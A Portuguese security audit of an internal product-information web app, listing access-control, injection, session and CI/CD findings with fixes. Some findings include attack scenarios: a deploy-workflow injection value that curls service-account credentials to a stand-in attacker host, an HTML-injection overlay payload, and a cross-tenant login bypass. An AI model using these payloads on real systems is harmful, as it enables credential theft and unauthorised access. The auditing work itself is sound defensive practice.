# Auditoria de segurança · PIM Sogrape

- Data: 04/12/2026
- Âmbito: repositório `/home/user/pim`, branch `claude/inspiring-gates-gx85c3`, commit `1bb34c7` (inclui o CI/deploy da iteração 4 e as correções RGPD). As linhas citadas referem-se a esse commit.
- Método: só análise estática de código e configuração, `npm audit` local. Sem testes contra URLs reais (não há deploy).
- Referências: OWASP Top 10:2025, OWASP ASVS 5.0 nível L2 (app interna de tamanho L com integração SAP).
- Fora de âmbito: `mvp/index.html` (só referência, não é publicado).

## 1. Resumo

**Veredicto: Não pronta para produção.** A base é boa (regras Firestore e Storage negam por defeito, papéis verificados no servidor, testes de regras, CSP sem `unsafe-inline` em scripts, deploy por Workload Identity), mas há três problemas de nível alto que convém fechar antes do primeiro utilizador real.

| Severidade | N.º |
|---|---|
| Crítico | 0 (1 pode passar a crítico, ver A1) |
| Alto | 3 |
| Médio | 9 |
| Baixo | 6 |

Os 3 mais urgentes:

1. **A1** · O acesso depende só do domínio do email no token. Se a app registada no Entra ID aceitar contas de outros tenants, qualquer pessoa pode entrar como `@sogrape.pt` e ler todos os dados.
2. **A2** · Injeção de HTML armazenada: vários campos dos documentos entram em `innerHTML` sem `esc()`. Hoje só a CSP do hosting impede que isto seja XSS.
3. **A3** · Os perfis (Customer care, PDM, Dados mestre) só existem na UI. No servidor, qualquer editor pode aprovar fichas técnicas, ligar SKU, aprovar projetos e reescrever qualquer entidade.

## 2. Modelo de ameaças

**Ativos**

- Dados de produto e de materiais de embalagem antes do lançamento (nomes, mercados, clientes, listas técnicas): confidenciais do ponto de vista comercial.
- Fichas técnicas (PDF) de fornecedores, no bucket `sogrape-ai-studio-pim`.
- Integridade do que chega ao SAP (SKU, códigos de material, aprovações): um erro aqui passa para o ERP.
- Diretório de utilizadores (nome, email, papel, perfis) e trilho de auditoria (`log`).
- Contas e credenciais do projeto partilhado `sogrape-ai-studio` (Auth, contas de serviço).

**Atores**

- Colaborador Sogrape sem papel (entra pela primeira vez).
- Leitor, editor e administrador do PIM, incluindo um editor malicioso ou com a conta comprometida.
- Ex-colaborador com sessão ainda aberta num dispositivo.
- Atacante externo com conta Microsoft de outro tenant.
- Código de outras apps do mesmo projeto Firebase.
- Quem tenha acesso de escrita ao repositório GitHub.

**Fronteiras de confiança**

1. Browser ⇄ Firestore/Storage: o cliente fala diretamente com a base, por isso as regras são a única barreira.
2. Browser ⇄ Cloud Functions (`pimSapGateway`, `pimAnalyzeFt`).
3. Cloud Functions ⇄ SAP e modelo de IA (por configurar).
4. Firebase Auth ⇄ Microsoft Entra ID.
5. GitHub Actions ⇄ GCP (Workload Identity Federation).

**Ameaças principais**

1. Entrar com uma conta externa que declara um email `@sogrape.pt` (A1).
2. Um editor injeta HTML que corre na sessão do administrador (A2).
3. Um editor de um perfil executa ações de outro perfil: aprova uma FT ou liga um SKU (A3).
4. Um editor apaga ou falsifica histórico, ou altera dados sem deixar rasto (M1).
5. Um documento malformado deixa a app inutilizável para toda a gente (M2).
6. Um ex-colaborador mantém acesso (M3) ou continua a abrir PDFs com URLs guardados (M4).
7. Outras apps do projeto partilhado leem ou alteram dados do PIM (M8).
8. Injeção de comandos no pipeline de deploy (M6).

## 3. Achados

### Alto

#### A1 · Acesso decidido só pelo domínio do email; o tenant Microsoft não é verificado no servidor

- Categoria: A07 Autenticação, A01 Controlo de acessos (ASVS V6, V8).
- Severidade: **Alto**. Passa a **Crítico** se a app registada no Entra ID for multi-tenant (por confirmar na consola Azure).
- Evidência:
  - `firestore.rules:11-16`: `sogrape()` só exige `token.email` a terminar em `@sogrape.pt` e `sign_in_provider == 'microsoft.com'`. Não verifica o tenant (`tid`) nem `email_verified`.
  - `storage.rules:7-11` e `functions/src/index.ts:19-23`: também só o domínio do email.
  - `src/services/firebase.ts:35-41`: a restrição ao tenant é o parâmetro `tenant` do pedido OAuth, que o cliente controla. Com `VITE_MS_TENANT_ID` vazio (o valor por omissão em `.env.example:15`) nem isso há.
  - `src/main.ts:112`: a verificação do domínio no cliente só esconde a UI.
  - `firestore.rules:29-35`: qualquer conta que passe `sogrape()` cria o seu registo como `viewer` e passa a ler tudo (ver M5).
- Cenário: o atacante cria um tenant Entra próprio e um utilizador com o atributo `mail` igual a `alguem@sogrape.pt` (o atributo `email` do Entra não é verificado; é a classe de falhas "nOAuth"). Chama o Firebase Auth diretamente pela REST API `signInWithIdp`, ou pelo SDK sem o parâmetro `tenant`. Se a app Entra aceitar "contas em qualquer diretório organizacional", o Firebase emite um ID token com `email=alguem@sogrape.pt` e `sign_in_provider=microsoft.com`. As regras aceitam esse token, o registo é criado como leitor e o atacante lê projetos, produtos, materiais, rascunhos, a lista de utilizadores e, depois de `pimSyncRoleClaim` lhe dar o claim, os PDFs.
- Correção:
  1. Registar a app no Entra como **single-tenant** ("Accounts in this organizational directory only") e confirmá-lo na lista de verificação de `docs/operacao.md`.
  2. Validar o tenant no servidor com uma blocking function do Identity Platform:
     ```ts
     import { beforeUserSignedIn, beforeUserCreated, HttpsError } from 'firebase-functions/v2/identity';
     const TID = process.env.SOGRAPE_TENANT_ID!;
     const check = (e: any) => {
       const tok = e.credential?.idToken; // requer idToken: true
       const claims = tok ? JSON.parse(Buffer.from(tok.split('.')[1], 'base64url').toString()) : {};
       if (e.credential?.providerId !== 'microsoft.com' || claims.tid !== TID) throw new HttpsError('permission-denied', 'Conta não autorizada');
     };
     export const pimBeforeCreate = beforeUserCreated({ idToken: true }, check);
     export const pimBeforeSignIn = beforeUserSignedIn({ idToken: true }, check);
     ```
     Gravar o `tid` num custom claim (por exemplo `msTid`) e exigi-lo também nas regras: `request.auth.token.msTid == '<tenant>'`.
  3. Não aceitar email como identificador: usar o `oid` do Entra, ou um registo pré-aprovado (ver M5).

#### A2 · Injeção de HTML armazenada: campos de documentos inseridos em `innerHTML` sem escape

- Categoria: A05 Injeção, XSS (ASVS V1.2, V3.4).
- Severidade: **Alto**. Hoje é injeção de HTML sem execução de script, porque a CSP de `firebase.json:22` bloqueia scripts e handlers inline. Fora do Firebase Hosting (`vite preview`, outro hosting, uma CSP alterada) passa a XSS armazenado.
- Evidência. Toda a UI é desenhada com `main().innerHTML = banners + html` (`src/app/legacy.js:693`). Estes valores vêm de documentos que qualquer editor escreve e entram sem `esc()`:
  - `src/app/legacy.js:551`: `${a.key}` e `'SKU '+a.sku+'...'` (texto do chip do produto).
  - `src/app/legacy.js:281`: `${(df.step || 0) + 1}` (se `step` for uma string, é concatenada tal e qual) e `fmtD(dr.updated.slice(0, 10))`.
  - `src/app/legacy.js:22` e `:238`: `fmtD` e `fmtDT` devolvem o valor original sem escape quando a data é inválida (no `catch`). Chamadas com dados de documentos em `:43` (`m.wf[...]`), `:299` (`p.approvedAt`), `:303` (`f.handoff.at`, `f.due`), `:542` (`p.due`), `:578` (`x.ts` do histórico).
  - Identificadores lidos do campo `id` dos dados (não do ID do documento) e postos dentro de atributos: `p.id` em `:105`, `:299`, `:308`, `:542`; `m.id` em `:36-45`, `:562`, `:581`, `:623`; `t.ent.id` e `t.ent.href` em `:100`; `dr.id` em `:281`, `:303`; `a.id` em `:327`, `:552-553`.
  - `:623`: `Aprovar v${ftCur.v}` (versão da FT vinda do documento).
  - As regras (`firestore.rules:48-83`) não validam tipos nem formatos (ver M2), por isso nada impede estes valores.
- Cenário: um editor (malicioso ou com a conta comprometida) escreve com o SDK um documento `projects/X` com `id: 'x" style="position:fixed;inset:0;opacity:0;z-index:99" data-act="ft-approve" data-id="m123'`. O valor sai do atributo `href="#projeto-..."` e cria uma camada invisível por cima da página. Quando um utilizador da equipa PDM abre Pedidos e clica em qualquer sítio, o delegador de cliques (`:724-725`) executa `ft-approve` sobre `m123`, que aprova a FT sem confirmação (`:830`), em nome da vítima. Outras variantes: `<img src="https://atacante/...">` para saber quem abre a página e quando (`img-src https:`), exfiltração de atributos com CSS (`style-src 'unsafe-inline'`), ou links falsos de "voltar a entrar".
- Correção:
  1. Escapar tudo o que é interpolado: `esc()` em `a.key`, `a.sku`, `df.step`, `ftCur.v` e em todos os `id` e `href`; fazer `fmtD`/`fmtDT` devolver `esc(d)` no `catch`.
  2. Passar a uma função de template que escape por omissão, por exemplo um tagged template `html\`...\`` que aplica `esc` a todos os `${}` e só aceita HTML marcado como seguro (`raw(ic('x'))`), em vez de rever caso a caso.
  3. Usar sempre o ID do documento Firestore como `id` (em `docsToState`, `src/services/store.ts:62-66`, forçar `v.id = id`) e validar o formato nas regras (`id.matches('^[a-z][0-9]{6,24}$')`).
  4. Ativar Trusted Types na CSP (`require-trusted-types-for 'script'`) depois de a renderização passar por uma política.
  5. Teste E2E que injete `"><b id=pwn>` em cada campo e confirme que `#pwn` não aparece.

#### A3 · Perfis e segregação de funções só na UI; qualquer editor faz qualquer ação de negócio

- Categoria: A01 Controlo de acessos ao nível da função (ASVS V8.2, V8.3); A06 Design inseguro.
- Severidade: **Alto** (integridade do que vai para o SAP).
- Evidência:
  - `firestore.rules:48-83`: `projects`, `pas`, `mps`, `adhoc`, `notifs` e `meta` aceitam `create, update` de qualquer `editor()`, sem olhar para `users/{uid}.profiles` nem para os campos alterados.
  - `src/app/legacy.js:742` (`approve`), `:743` (`unapprove`), `:803` (`link` de SKU), `:815` (`wf-done`), `:830` (`ft-approve`): nenhuma destas ações verifica o perfil do utilizador; o perfil só define o que a UI mostra.
  - `meta/owners` e `meta/fieldProfile` (`firestore.rules:78-83`): qualquer editor muda quem é responsável por quê.
  - O SKU ligado não é validado no cliente nem nas regras (`:803-806`); `validSku` só existe em `functions/src/sap/adapter.ts:23`.
- Cenário: um editor do Customer care, sozinho, marca a FT como aprovada, liga um SKU qualquer ao produto e aprova o projeto, coisas que o processo atribui a PDM e a Dados mestre. Quando a integração SAP passar a escrever, isto cria materiais errados no ERP sem que ninguém do perfil responsável intervenha.
- Correção:
  1. Pôr os perfis no servidor: custom claim `pimProfiles` (sincronizado como o `pimRole`) ou leitura de `users/{uid}` nas regras.
  2. Mover as transições de estado críticas (aprovar FT, ligar SKU, aprovar projeto, criar código SAP) para Cloud Functions `onCall` que verifiquem papel e perfil, validem o estado anterior e escrevam com Admin SDK. Nas regras, proibir esses campos ao cliente:
     ```
     allow update: if editor() && stamped() && smallDoc()
       && !request.resource.data.diff(resource.data).affectedKeys().hasAny(['sku', 'approved', 'approvedAt', 'ft', 'code', 'step', 'wf']);
     ```
  3. Exigir que quem aprova seja diferente de quem submeteu (quatro olhos) nas aprovações que vão para o SAP.

### Médio

#### M1 · Histórico de alterações escrito pelo cliente: incompleto e falsificável; mudanças de papel sem trilho

- Categoria: A09 Logging e alertas (ASVS V16).
- Evidência:
  - `src/app/legacy.js:236`: `logIt` cria a entrada no browser com `ts`, `by` (nome), `old`, `nw` e `after` (alteração depois da aprovação) escolhidos pelo cliente.
  - `firestore.rules:85-90`: só se exige `uid == auth.uid`; `ts`, `after`, `old`, `nw`, `l` e `by` são livres. Uma escrita direta em `pas`/`mps` não obriga a criar uma entrada no `log`.
  - `src/services/firebase.ts:109`: `_by`/`_at` guardam só o último autor de cada documento.
  - `src/services/firebase.ts:88` e `firestore.rules:36-44`: mudanças de papel e de perfis não deixam registo de quem as fez. `functions/src/index.ts:77` regista o novo papel, mas não o autor.
- Cenário: um editor altera a composição de um material já aprovado com o SDK e não cria entrada no histórico, ou cria uma com `after: false` e `ts` no passado. O separador "Histórico" e a contagem de "alterações após aprovação" passam a enganar quem audita. Um administrador promove alguém a `admin` sem que fique registado quem o fez.
- Correção: gerar o trilho no servidor com um trigger `onDocumentWritten` em `projects`, `pas`, `mps`, `meta` e `users`, que calcula o diff (antes e depois, `_by`, hora do servidor) e escreve numa coleção `audit` fechada ao cliente (`allow write: if false`). Fechar `log` à escrita do cliente, ou passar a tratá-lo só como vista. Enviar mudanças de papel para o Cloud Logging com alerta.

#### M2 · Regras sem validação de schema: dados malformados partem a app para todos

- Categoria: A10 Condições excecionais, A06 (ASVS V2.2, V15).
- Evidência:
  - `firestore.rules:25`: `smallDoc()` só limita o número de campos (`< 400`). Não há validação de tipos, tamanhos de strings ou campos permitidos em nenhuma coleção de dados (`:48-83`).
  - A UI assume tipos: `b.updated.localeCompare` (`src/app/legacy.js:281`), `pp.pas.map` (`:758`), `m.ft[m.ft.length-1]` (`:830`), etc.
  - `src/services/firebase.ts:95-101`: `loadAll` lê sempre todas as coleções inteiras, sem paginação.
- Cenário: um editor grava `drafts/x` com `updated: 1`. A partir daí, a página Pedidos lança exceção para todos os utilizadores (o `try/catch` de `:691` mostra "Não foi possível abrir esta página"). Documentos de quase 1 MiB em massa tornam o arranque lento para todos.
- Correção: funções de validação por coleção nas regras (`keys().hasOnly([...])`, `is string`, `size() <= n`, `is list`, `is timestamp`), validação defensiva ao ler (`docsToState` a descartar documentos inválidos) e paginação ou consultas por estado em vez de `loadAll`.

#### M3 · Sessões sem expiração e sem ligação ao ciclo de vida da conta Entra

- Categoria: A07 Autenticação, gestão de sessões (ASVS V7.3, V7.4).
- Severidade: Médio (Alto se houver acesso a partir de dispositivos pessoais).
- Evidência:
  - `src/services/firebase.ts:22`: `getAuth(app)` com a persistência por omissão (IndexedDB, sem limite). Não há `setPersistence`, timeout de inatividade nem duração máxima.
  - O refresh token do Firebase não depende do Entra: desativar a conta Microsoft de um colaborador não termina a sessão no PIM.
  - `src/services/firebase.ts:54` (`logout`) faz só `signOut` local; não há `revokeRefreshTokens`.
  - O acesso termina só se um administrador mudar o papel para `disabled` (`firestore.rules:18-22`).
- Cenário: um colaborador sai da empresa. A conta Entra é desativada, mas o browser do portátil pessoal continua no PIM como editor durante semanas, até alguém se lembrar de o desativar no PIM.
- Correção: blocking function `beforeUserSignedIn` e reautenticação periódica (por exemplo, guardar `auth_time` e exigir novo login ao fim de 8 a 12 h; timeout de inatividade de 30 a 60 min no cliente); função agendada que confirma no Microsoft Graph se a conta está ativa e, se não estiver, faz `revokeRefreshTokens` e põe o papel `disabled`; ou SCIM/grupos Entra para provisionar e desprovisionar. MFA e acesso condicional ficam no Entra (por confirmar).

#### M4 · URLs de download do Storage permanentes, que contornam as regras; claim `pimRole` desatualizado até 1 h

- Categoria: A01 Controlo de acessos, ficheiros (ASVS V5.3).
- Evidência:
  - `src/services/firebase.ts:145-146` e `src/app/legacy.js:828`: `getDownloadURL` devolve um URL com token de acesso que não expira e não passa pelas regras do Storage.
  - `storage.rules:12-13` e `functions/src/index.ts:66-78`: o papel vem de um custom claim que só se atualiza quando o ID token é renovado (até 1 h). Um utilizador desativado continua a ler e a carregar PDFs durante esse tempo.
- Cenário: um leitor guarda ou partilha o URL de uma FT confidencial (num email, num Teams, no histórico do browser). Depois de ser desativado no PIM ou de sair da empresa, o URL continua a abrir o PDF para quem o tiver, sem login.
- Correção: servir os PDFs por uma Cloud Function que verifica papel em `users/{uid}` e gera um **signed URL V4** com expiração curta (5 min), ou descarregar com `getBlob`/`getBytes` (passa pelas regras) e abrir via `URL.createObjectURL`. Revogar tokens de download existentes. Na mudança de papel, chamar também `revokeRefreshTokens(uid)` para forçar novo token.

#### M5 · Qualquer conta Sogrape fica com leitura de todos os dados no primeiro login

- Categoria: A01, menor privilégio (ASVS V8.1).
- Evidência: `firestore.rules:29-35` permite criar o próprio registo com `role == 'viewer'`; `firestore.rules:19` dá leitura de todas as coleções a `viewer`; `src/services/firebase.ts:64-76` cria o registo automaticamente.
- Cenário: qualquer um dos colaboradores da Sogrape (ou uma conta comprometida de qualquer área) abre o URL do PIM e passa a ler projetos ainda não lançados, clientes, mercados, rascunhos e o diretório de utilizadores, sem aprovação. Amplifica o impacto de A1.
- Correção: novo papel `pending` sem leitura, promovido por um administrador, ou acesso por grupos Entra (claim de grupo validado numa blocking function).

#### M6 · Injeção de comandos no workflow de deploy pelo input `only`

- Categoria: A03 Cadeia de fornecimento, CI/CD (ASVS V13).
- Evidência: `.github/workflows/deploy.yml:16-19` define o input livre `only`; `.github/workflows/deploy.yml:57` interpola-o diretamente no shell: `--only "${{ inputs.only }}"`.
- Cenário: quem tem permissão de escrita no repositório lança o workflow com `only = hosting:pim" ; curl -d @$GOOGLE_APPLICATION_CREDENTIALS https://atacante/ ; echo "`. O passo corre depois de `google-github-actions/auth` e entrega as credenciais federadas da conta de serviço de deploy, contornando a revisão do que se publica. Em prod há aprovação do Environment, mas quem aprova não costuma ler o input.
- Correção: passar o input por variável de ambiente e validá-lo com uma lista fechada:
  ```yaml
  - name: Deploy
    env: { ONLY: '${{ inputs.only }}' }
    run: |
      [[ "$ONLY" =~ ^((hosting|firestore|storage|functions):pim,?)+$ ]] || { echo "only inválido"; exit 1; }
      npx firebase deploy --project "${{ inputs.environment }}" --only "$ONLY" --non-interactive
  ```
  Ou trocar por um `type: choice`.

#### M7 · CSP com fontes amplas que facilitam a exfiltração e o abuso de A2

- Categoria: A02 Configuração (ASVS V3.4).
- Evidência: `firebase.json:22`: `img-src 'self' data: https:` (qualquer host), `style-src 'unsafe-inline'`, `connect-src` com `https://*.run.app`, `https://*.cloudfunctions.net` e `https://*.googleapis.com` (domínios onde qualquer pessoa publica serviços), `script-src https://www.gstatic.com https://apis.google.com` (domínios grandes; a viabilidade de bypass está por confirmar). Não tem `require-trusted-types-for`.
- Cenário: com a injeção de A2, `<img src="https://atacante.run.app/?...">` ou CSS com `background:url(https://...)` enviam para fora o que a vítima vê. Se algum dia entrar um script (dependência comprometida), `fetch('https://atacante.run.app')` está permitido.
- Correção: `img-src 'self' data: https://firebasestorage.googleapis.com`; `connect-src` só com os hosts exatos (`firestore.googleapis.com`, `firebasestorage.googleapis.com`, `identitytoolkit.googleapis.com`, `securetoken.googleapis.com`, `europe-west1-<projeto>.cloudfunctions.net`); retirar `www.gstatic.com` se não for preciso; mover os `style="..."` para classes para poder retirar `'unsafe-inline'`; adicionar `report-to` para recolher violações.

#### M8 · Projeto Firebase partilhado com outras apps: contas de serviço e utilizadores em comum

- Categoria: A01, A02, menor privilégio na cloud (ASVS V13.2). Por confirmar no IAM.
- Evidência: `.firebaserc:3-4` (`sogrape-ai-studio`); comentário em `firestore.rules:3` e `.env.example:9` ("o projeto é partilhado com outras apps"); `functions/src/index.ts:14` usa a conta de serviço de computação por omissão (sem `serviceAccount`); `functions/src/index.ts:72-75` faz merge de claims com os das outras apps no mesmo pool de utilizadores.
- Cenário: uma Cloud Function de outra app do AI Studio, com a conta de serviço por omissão (normalmente com o papel Editor), tem acesso total à base `pim` e ao bucket do PIM: uma falha nessa app expõe os dados do PIM. Outra app que chame `setCustomUserClaims(uid, {...})` sem merge apaga o `pimRole` (perda de acesso ao Storage) ou pode defini-lo.
- Correção: projeto Firebase próprio para o PIM em prod (staging já tem um, `.firebaserc:5`); se não for possível, conta de serviço dedicada com papéis mínimos (`roles/datastore.user` com condição IAM sobre a base `pim`, `roles/storage.objectAdmin` só no bucket do PIM) e `serviceAccount` explícito em `setGlobalOptions`; namespacing dos claims e revisão do código das outras apps que mexem em claims.

#### M9 · Dependências com vulnerabilidades conhecidas

- Categoria: A03 Cadeia de fornecimento.
- Evidência (`npm audit` de 04/12/2026):
  - Produção da app: `firebase@11.10.0` → `@grpc/grpc-js <1.13.6` (alto: GHSA-m9gg-hp2v-232j, GHSA-f596-whhp-79r4). No browser o Firestore não usa gRPC nativo, por isso o impacto é baixo.
  - Produção das functions: `firebase-admin@13.10.0` → `uuid <11.1.1` (moderado, GHSA-w5hq-g745-h8pq); não explorável no uso atual.
  - Desenvolvimento: `vitest` (crítico, path traversal no mocker), `tinypool` (crítico, prototype pollution → RCE), `tar` (crítico), `basic-ftp`, `zod` e `proxy-agent` (altos) via `firebase-tools`. O risco está na máquina de desenvolvimento e no runner de CI.
- Correção: atualizar `firebase` (12.x), `firebase-admin`, `vitest` (>= 4.1.11) e `firebase-tools`; `npm audit --omit=dev --audit-level=high` e Dependabot/Renovate no CI.

### Baixo

#### B1 · Cloud Functions sem App Check nem limites por utilizador

- Evidência: `functions/src/index.ts:34` (`enforceAppCheck: false`), `:52` (sem App Check); só `maxInstances: 10` (`:14`).
- Cenário: um editor chama `pimAnalyzeFt` em ciclo e gera custos de IA, ou um leitor enumera SKU no SAP via `pimSapGateway` quando a integração estiver ligada.
- Correção: `enforceAppCheck: true` (reCAPTCHA Enterprise), quota por `uid` (contador em Firestore com janela) e limite de tamanho do PDF antes de chamar o modelo.

#### B2 · Eliminação definitiva por qualquer editor

- Evidência: `firestore.rules:56, 61, 66, 71`: `allow delete: if editor()` em `pas`, `mps`, `drafts`, `adhoc`; `src/services/store.ts:146-148` apaga tudo o que desaparece do estado local.
- Cenário: um editor (ou um bug de sincronização) apaga produtos e materiais de todos os projetos. A recuperação depende do PITR, que está documentado (`docs/operacao.md:67`) mas não se pode verificar no código.
- Correção: soft delete (`deletedAt`, `deletedBy`) com eliminação física só por administrador ou por função; confirmar o PITR e testar um restauro.

#### B3 · Uploads de PDF sem verificação de conteúdo nem quota

- Evidência: `storage.rules:16-22` confia no `contentType` declarado pelo cliente; `src/services/firebase.ts:139-141` força `application/pdf`; não há análise antimalware nem limite de ficheiros por material ou utilizador.
- Correção: trigger `onObjectFinalized` que valida a assinatura `%PDF-`, passa um antimalware (por exemplo Cloud Run com ClamAV) e põe o ficheiro em quarentena se falhar; limite de versões por material.

#### B4 · Source maps publicados em produção

- Evidência: `vite.config.ts:4` (`sourcemap: true`); `dist/assets/*.js.map` é servido pelo hosting (`firebase.json:9-11` só ignora dotfiles).
- Correção: `sourcemap: 'hidden'` e enviar os mapas só para a ferramenta de erros, ou acrescentar `"**/*.map"` a `ignore`.

#### B5 · Modo local "fail-open" se faltar configuração no build

- Evidência: `src/config.ts:28-32` passa a `mode: 'local'` quando falta `VITE_FIREBASE_PROJECT_ID`; `src/main.ts:72-93` arranca como `admin` com dados de exemplo e `allowSeed` ativo.
- Cenário: um build de produção sem variáveis publica uma app que funciona, com dados só no browser. Os utilizadores podem registar pedidos reais que nunca chegam ao servidor. Não expõe dados, mas falha aberto.
- Correção: em `import.meta.env.PROD`, recusar arrancar sem configuração Firebase; falhar o workflow de deploy se faltarem `VITE_*`.

#### B6 · Endurecimento do CI/CD

- Evidência: `.github/workflows/ci.yml:16-20` e `deploy.yml:31-33, 52` usam ações por tag (`@v4`, `@v2`) e não por SHA; `deploy.yml:35` não corre `test:rules` antes de publicar regras; não há SAST nem scanner de segredos.
- Correção: fixar ações por SHA; correr `npm run test:rules` no deploy; adicionar CodeQL, `gitleaks` e `npm audit --omit=dev` como gates.

## 4. Checklist OWASP Top 10:2025

| # | Tema | Estado | Notas |
|---|---|---|---|
| A01 | Controlo de acessos | Vulnerável | A3, M4, M5, M8. Positivo: negar por defeito (`firestore.rules:99-101`, `storage.rules:25-27`), autopromoção impedida (`:36-44`), papéis verificados no servidor. |
| A02 | Configuração | Parcial | M7, B4, B5. Positivo: HSTS, nosniff, Referrer-Policy, Permissions-Policy, COOP, `frame-ancestors 'none'`, `object-src 'none'`. |
| A03 | Cadeia de fornecimento | Parcial | M6, M9, B6. Lockfiles versionados; deploy por WIF sem chaves. |
| A04 | Criptografia | Conforme | TLS e cifra em repouso geridos pela Google; sem passwords nem cifra própria. |
| A05 | Injeção | Vulnerável | A2. Sem SQL, `eval` ou shell com input na app. Saída da IA limpa por `sanitizeValues` (`functions/src/ai/analyzer.ts:17-26`). |
| A06 | Design inseguro | Vulnerável | A3, M2, B1. |
| A07 | Autenticação | Vulnerável | A1, M3. MFA delegado ao Entra (por confirmar). |
| A08 | Integridade | Parcial | M1. Sem scripts nem estilos de CDN (fontes servidas localmente desde `1bb34c7`). |
| A09 | Logging e alertas | Vulnerável | M1. Sem alertas definidos. |
| A10 | Condições excecionais | Parcial | M2. Erros das functions são genéricos (`functions/src/index.ts:44-48`). |

## 5. ASVS 5.0 L2: áreas adicionais

- **APIs (Firestore como API):** autenticação em todos os acessos (Conforme); validação de schema (Vulnerável, M2); mass assignment (Vulnerável, A3: o cliente escreve documentos inteiros com `set`, `src/services/firebase.ts:109`); paginação (em falta, M2).
- **Ficheiros:** tipo e tamanho nas regras (Parcial, B3); nomes gerados no cliente mas limpos (`src/services/firebase.ts:139`); URLs sem expiração (Vulnerável, M4).
- **Frontend:** nenhum segredo no bundle (Conforme: a config web do Firebase não é secreta; `functions/.env.*` só tem o nome do bucket); localStorage só no modo local e para preferências de UI (Conforme); CSP presente mas ampla (M7).
- **Infraestrutura:** ambientes separados para staging (Conforme, `.firebaserc:5`); menor privilégio (M8); backups documentados mas não verificados (B2).

## 6. Plano de correção

1. [Alto] A1: confirmar que a app Entra é single-tenant; blocking function com `tid`; claim de tenant nas regras.
2. [Alto] A2: escapar `a.key`, `a.sku`, `df.step`, `ftCur.v`, ids e `href`; `fmtD`/`fmtDT` com `esc`; template com escape por omissão; id do documento como fonte de verdade; teste E2E de injeção.
3. [Alto] A3: perfis no servidor; transições críticas por Cloud Function; campos de estado proibidos ao cliente.
4. [Médio] M6: validar o input `only` antes de versionar o workflow.
5. [Médio] M1: auditoria por trigger no servidor; fechar `log` ao cliente.
6. [Médio] M5: papel `pending` ou grupos Entra.
7. [Médio] M4: signed URLs curtos ou `getBlob`; revogar tokens; `revokeRefreshTokens` ao mudar papel.
8. [Médio] M3: limite de sessão, reautenticação e desprovisionamento ligado ao Entra.
9. [Médio] M2: validação de schema nas regras e na leitura.
10. [Médio] M7: CSP com hosts exatos.
11. [Médio] M8: projeto ou conta de serviço dedicados.
12. [Médio] M9: atualizar dependências; audit no CI.
13. [Baixo] B1 a B6.

## 7. O que não foi possível verificar

- Configuração real do Entra ID (single ou multi-tenant, MFA, acesso condicional) e do provider Microsoft no Firebase: decide a severidade de A1.
- IAM do projeto `sogrape-ai-studio` (contas de serviço, papéis, outras apps): M8.
- PITR, exports e restauro: B2.
- Regras e headers efetivamente publicados (não há deploy); comportamento real da CSP no browser.
- Integração SAP e modelo de IA: ainda não existem (`NotConfiguredSapAdapter`, `ftModel = null`). Quando existirem, rever autenticação ao SAP, segredos no Secret Manager, prompt injection indireta através dos PDFs e limites de custo.
- O branch avançou durante a auditoria (de `c130e33` para `1bb34c7`); os achados foram reconfirmados no commit final.

## 8. Recomendações de processo

- CI com CodeQL (JavaScript/TypeScript), `gitleaks`, `npm audit --omit=dev --audit-level=high` e Dependabot.
- Alargar `tests/rules/` com casos negativos para A1 (outro provider ou tenant), A3 (editor sem perfil) e M2 (tipos inválidos).
- Pentest interno em staging antes de abrir a todos os utilizadores e de ligar o SAP.
- Enquadramento legal: o PIM trata sobretudo dados de produto; os dados pessoais são o diretório de utilizadores. Aplica-se o RGPD art. 32.º (segurança adequada) e 33.º (notificação em 72 h). Rever em conjunto com a auditoria RGPD (`docs/auditoria-rgpd-2026-12-04.md`). A aplicabilidade do DL 125/2025 (NIS2) depende da classificação da Sogrape como entidade essencial ou importante e não foi avaliada aqui.
